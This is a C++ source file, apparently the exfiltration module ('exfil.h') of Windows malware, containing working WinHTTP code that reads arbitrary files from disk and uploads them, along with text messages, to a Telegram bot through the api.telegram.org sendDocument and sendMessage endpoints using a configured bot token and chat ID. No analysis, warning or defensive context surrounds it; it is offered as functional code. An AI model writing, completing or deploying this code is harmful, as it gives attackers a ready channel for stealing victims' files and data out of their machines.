#include "exfil.h"
#include <fstream>
#include "utils.h"
#include <windows.h>
#include <winhttp.h>
#include <vector>

#pragma comment(lib, "winhttp.lib")

static std::wstring ToW(const std::string& s) { return Utf8ToWide(s); }

static std::string BuildMultipart(const std::string& boundary, const std::string& chatId,
                                   const std::string& caption, const std::string& filename,
                                   const std::vector<char>& data) {
    std::string out;
    out += "--" + boundary + "\r\n";
    out += "Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n" + chatId + "\r\n";
    if (!caption.empty()) {
        out += "--" + boundary + "\r\n";
        out += "Content-Disposition: form-data; name=\"caption\"\r\n\r\n" + caption + "\r\n";
    }
    out += "--" + boundary + "\r\n";
    out += "Content-Disposition: form-data; name=\"document\"; filename=\"" + filename + "\"\r\n";
    out += "Content-Type: application/octet-stream\r\n\r\n";
    out.append(data.data(), data.size());
    out += "\r\n--" + boundary + "--\r\n";
    return out;
}

static bool HttpPost(const std::wstring& url, const std::string& contentType,
                     const std::vector<char>& body) {
    HINTERNET hSession = WinHttpOpen(L"WinHTTP", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;

    URL_COMPONENTS uc = { sizeof(uc) };
    wchar_t host[256], path[1024];
    uc.lpszHostName = host; uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path;  uc.dwUrlPathLength = 1024;
    WinHttpCrackUrl(url.c_str(), 0, 0, &uc);

    HINTERNET hConnect = WinHttpConnect(hSession, host, uc.nPort, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", path, nullptr,
                                            WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            uc.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0);

    std::wstring ct = Utf8ToWide(contentType);
    WinHttpAddRequestHeaders(hRequest, (L"Content-Type: " + ct).c_str(), -1, WINHTTP_ADDREQ_FLAG_ADD);

    BOOL ok = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                                 (LPVOID)body.data(), (DWORD)body.size(), (DWORD)body.size(), 0);
    if (ok) ok = WinHttpReceiveResponse(hRequest, nullptr);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return ok != FALSE;
}

bool SendText(const TgConfig& cfg, const std::string& text) {
    std::wstring url = L"https://api.telegram.org/bot" + ToW(cfg.token) + L"/sendMessage";
    std::string body = "chat_id=" + cfg.chatId + "&text=" + text;
    return HttpPost(url, "application/x-www-form-urlencoded",
                    std::vector<char>(body.begin(), body.end()));
}

bool SendDocument(const TgConfig& cfg, const std::wstring& file, const std::string& caption) {
    std::ifstream f(file, std::ios::binary);
    if (!f) return false;
    std::vector<char> data((std::istreambuf_iterator<char>(f)), {});

    std::string boundary = "----boundary" + std::to_string(GetTickCount64());
    auto fname = WideToUtf8(file);
    auto pos = fname.find_last_of("\\/");
    if (pos != std::string::npos) fname = fname.substr(pos + 1);

    auto body = BuildMultipart(boundary, cfg.chatId, caption, fname, data);
    std::wstring url = L"https://api.telegram.org/bot" + ToW(cfg.token) + L"/sendDocument";
    return HttpPost(url, "multipart/form-data; boundary=" + boundary,
                    std::vector<char>(body.begin(), body.end()));
}
